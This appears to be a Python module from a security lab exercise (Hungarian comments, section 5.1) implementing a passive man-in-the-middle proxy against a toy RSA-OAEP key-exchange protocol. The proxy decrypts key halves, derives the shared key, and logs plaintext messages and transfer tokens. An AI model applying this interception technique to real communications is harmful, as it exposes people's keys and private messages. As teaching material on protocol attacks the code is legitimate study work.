"""Tamado proxy: passziv MITM (5.1).

A proxy a sajat pubkulcsat regisztralja az aldozatok neve ala, igy minden
kozottuk meno boritek hozza erkezik. A kulcscsere RSA-retegen visszafejti a
halfsecret-et (sajat priv), megismeri a valodi kulcs-feleket, majd a cimzett
VALODI pubkulcsaval ujratitkositva tovabbitja -> a ket aldozat ugyanazt a K-t
szamolja, amit a proxy is. A msg-eket igy K-val visszafejti (naplozza), es
valtozatlanul tovabbitja (mindket oldal ugyanazt a K-t hasznalja).
"""
from __future__ import annotations

import threading

from common.envelope import Envelope, make_envelope, decode_ack
from common.keyderive import derive_key
from common.rsa_oaep import wire_to_pub, oaep_encrypt, oaep_decrypt
from common.symmetric import decrypt_msg, KEY_LEN
from common.transfer import parse_transfer, received_log


class Bridge:
    def __init__(self, session_id: str):
        self.session_id = session_id
        self.initiator = None
        self.chosen = None
        self.key_a = None
        self.key_b = None
        self.K = None


class ProxyCore:
    def __init__(self, priv, log, send):
        self.priv = priv               # proxy RSA privat kulcs
        self.log = log
        self.send = send               # (url, envelope_dict) -> None
        self.victims: dict[str, dict] = {}   # id -> valodi rekord {url, pubkey}
        self.mode = None
        self.bridges: dict[str, Bridge] = {}
        self._lock = threading.Lock()

    def configure_passive(self, victims_real: dict) -> None:
        self.victims = victims_real
        self.mode = "passive"

    def handle(self, env: Envelope) -> None:
        with self._lock:
            self._handle(env)

    def _forward(self, env: Envelope, payload: bytes) -> None:
        target = self.victims.get(env.to)
        if target is None:
            self.log.event(env.session_id, f"no victim {env.to}, dropping")
            return
        out = make_envelope(env.type, env.frm, env.to, env.session_id, payload)
        self.send(target["url"], out)

    def _decrypt_msg(self, chosen, K, payload: bytes) -> str:
        if chosen["mode"] == "ECB":
            return decrypt_msg(chosen, K, None, payload).decode("utf-8", "replace")
        bs = chosen["blocksize"]
        return decrypt_msg(chosen, K, payload[:bs], payload[bs:]).decode("utf-8", "replace")

    def _handle(self, env: Envelope) -> None:
        br = self.bridges.setdefault(env.session_id, Bridge(env.session_id))
        typ = env.type

        if typ == "hello":
            br.initiator = env.frm
            self.log.event(env.session_id, f"hello {env.frm} -> {env.to} (forward)")
            self._forward(env, env.payload)

        elif typ == "ack":
            _, br.chosen = decode_ack(env.payload)
            self.log.event(env.session_id, f"ack chosen={br.chosen} (forward)")
            self._forward(env, env.payload)

        elif typ == "halfsecret":
            key_half = oaep_decrypt(self.priv, env.payload)
            if env.frm == br.initiator:
                br.key_a = key_half
                self.log.event(env.session_id, f"key_A={key_half.hex()}")
            else:
                br.key_b = key_half
                self.log.event(env.session_id, f"key_B={key_half.hex()}")
            # ujratitkositas a cimzett valodi pubkulcsaval
            target = self.victims.get(env.to)
            if target is not None:
                payload = oaep_encrypt(wire_to_pub(target["pubkey"]), key_half)
                self._forward(env, payload)
            if br.key_a and br.key_b and br.K is None and br.chosen:
                L = KEY_LEN.get(br.chosen["cipher"], br.chosen["blocksize"])
                br.K = derive_key(br.key_a, br.key_b, L)
                self.log.event(env.session_id, f"shared key K={br.K.hex()}")

        elif typ == "msg":
            if br.K and br.chosen:
                text = self._decrypt_msg(br.chosen, br.K, env.payload)
                self.log.event(env.session_id, f"plaintext {env.frm}->{env.to}: {text[:80]}")
                tr = parse_transfer(text)
                if tr:
                    self.log.event(env.session_id, received_log(tr["amount"], tr["token"]))
            self._forward(env, env.payload)   # valtozatlanul (ugyanaz a K mindket oldalon)

        elif typ == "bye":
            self._forward(env, env.payload)
